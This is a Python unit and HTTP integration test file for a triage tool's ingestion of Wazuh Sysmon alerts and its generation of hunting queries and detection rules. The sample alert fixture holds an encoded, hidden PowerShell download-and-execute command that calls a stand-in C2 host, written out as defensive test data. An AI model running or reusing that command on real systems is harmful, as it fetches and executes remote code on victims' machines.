"""Unit & HTTP integration tests for Wazuh SIEM alert ingestion and Respond & Hunt Wazuh outputs."""

import base64
import json
import os
import tempfile
import threading
import unittest
import urllib.error
import urllib.request
import xml.etree.ElementTree as ET
from http.server import ThreadingHTTPServer
from pathlib import Path
from unittest.mock import patch

from triagetool.config import RuntimeConfig
from triagetool.gui.server import _make_handler
from triagetool.response_kit import build_response_kit
from triagetool.storage import HistoryStore
from triagetool.wazuh import ingest_wazuh_alert, parse_wazuh_alert


def _sample_sysmon_alert() -> dict:
    ps_inner = "IEX (New-Object Net.WebClient).DownloadString('http://c2.wazuh-sim.invalid/p.ps1')"
    enc = base64.b64encode(ps_inner.encode("utf-16le")).decode("ascii")
    return {
        "id": "1735412400.42",
        "timestamp": "2026-12-28T22:00:00Z",
        "agent": {"id": "001", "name": "WIN11-LAB", "ip": "192.168.1.50"},
        "rule": {
            "id": "61603",
            "level": 10,
            "description": "Sysmon - Suspicious PowerShell Execution",
            "groups": ["windows", "sysmon", "sysmon_event1"],
            "mitre": {"id": ["T1059.001"]},
        },
        "data": {
            "win": {
                "system": {"eventID": "1"},
                "eventdata": {
                    "user": "WIN11-LAB\\Analyst",
                    "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "commandLine": f"powershell.exe -nop -w hidden -enc {enc}",
                    "hashes": "SHA256=" + "b" * 64 + ",MD5=" + "c" * 32,
                    "destinationIp": "198.51.100.77",
                    "queryName": "c2.wazuh-sim.invalid",
                },
            }
        },
    }


class TestWazuhIntegration(unittest.TestCase):
    def test_parse_and_ingest_sysmon_alert_creates_case_and_blast_radius(self):
        alert = _sample_sysmon_alert()
        parsed = parse_wazuh_alert(alert)
        self.assertEqual(parsed["agent_name"], "WIN11-LAB")
        self.assertEqual(parsed["username"], "WIN11-LAB\\Analyst")
        self.assertEqual(parsed["sha256"], "b" * 64)
        self.assertIn("198.51.100.77", parsed["external_ips"])
        self.assertIn("c2.wazuh-sim.invalid", parsed["domains"])

        with tempfile.TemporaryDirectory() as td:
            db = Path(td) / "wazuh.db"
            st = HistoryStore(db)
            cfg = RuntimeConfig(online=False, cache_path=db)

            out = ingest_wazuh_alert(alert, cfg, st)
            self.assertTrue(out["ok"])
            self.assertIsNotNone(out["case_id"])
            self.assertGreaterEqual(out["result"]["risk_score"], 7.0)

            case = st.get_case(out["case_id"])
            assert case is not None
            asset_ids = {(a["asset_type"], a["identifier"]) for a in case["assets"]}
            self.assertIn(("host", "WIN11-LAB"), asset_ids)
            self.assertIn(("user", "WIN11-LAB\\Analyst"), asset_ids)
            self.assertTrue(any(ev["actor"] == "wazuh" for ev in case["timeline"]))

            # Second alert for same Windows agent reuses the open case instead of duplicating
            out2 = ingest_wazuh_alert(alert, cfg, st)
            self.assertEqual(out2["case_id"], out["case_id"])

            # Distinct host whose name is a prefix ("WIN1") must NOT merge into "WIN11-LAB"
            alert_win1 = json.loads(json.dumps(alert))
            alert_win1["agent"]["name"] = "WIN1"
            alert_win1["data"]["win"]["eventdata"]["hashes"] = "SHA256=" + "D" * 64 + ",IMPHASH=" + "E" * 32
            parsed_w1 = parse_wazuh_alert(alert_win1)
            self.assertEqual(parsed_w1["sha256"], "d" * 64)
            self.assertEqual(parsed_w1["md5"], "")  # Must NOT misread IMPHASH as MD5
            out_win1 = ingest_wazuh_alert(alert_win1, cfg, st)
            self.assertNotEqual(out_win1["case_id"], out["case_id"])

            # Respond & Hunt generates Wazuh DQL and valid local_rules.xml
            kit = build_response_kit(out["result"])
            self.assertIn("data.win.eventdata.hashes", kit["wazuh_dql"])
            self.assertIn("c2.wazuh-sim.invalid", kit["wazuh_dql"])
            xml_str = kit["wazuh_rule_xml"]
            self.assertIn("local_rules.xml", xml_str)
            # Strip XML comment and verify the <group> XML parses cleanly
            xml_body = "\n".join(ln for ln in xml_str.splitlines() if not ln.strip().startswith("<!--"))
            root = ET.fromstring(xml_body)
            self.assertEqual(root.tag, "group")
            self.assertGreaterEqual(len(root.findall("rule")), 1)

    def test_wazuh_http_endpoint_and_optional_token_guard(self):
        alert = _sample_sysmon_alert()
        with tempfile.TemporaryDirectory() as td:
            cfg = RuntimeConfig(online=False, cache_path=Path(td) / "srv.db")
            srv = ThreadingHTTPServer(("127.0.0.1", 0), _make_handler(cfg))
            port = srv.server_address[1]
            threading.Thread(target=srv.serve_forever, daemon=True).start()
            try:
                with patch.dict(os.environ, {"TRIAGETOOL_WAZUH_TOKEN": "lab-secret-123"}):
                    # Missing token -> 401
                    bad_req = urllib.request.Request(
                        f"http://127.0.0.1:{port}/api/integrations/wazuh",
                        data=json.dumps(alert).encode("utf-8"),
                        headers={"Content-Type": "application/json"},
                    )
                    with self.assertRaises(urllib.error.HTTPError) as ctx:
                        urllib.request.urlopen(bad_req)
                    self.assertEqual(ctx.exception.code, 401)

                    # Valid token -> 200 + auto-case
                    ok_req = urllib.request.Request(
                        f"http://127.0.0.1:{port}/api/integrations/wazuh",
                        data=json.dumps(alert).encode("utf-8"),
                        headers={"Content-Type": "application/json", "X-TriageTool-Token": "lab-secret-123"},
                    )
                    resp = json.loads(urllib.request.urlopen(ok_req).read().decode("utf-8"))
                    self.assertTrue(resp["ok"])
                    self.assertIsNotNone(resp["case_id"])
            finally:
                srv.shutdown()
                srv.server_close()


if __name__ == "__main__":
    unittest.main()
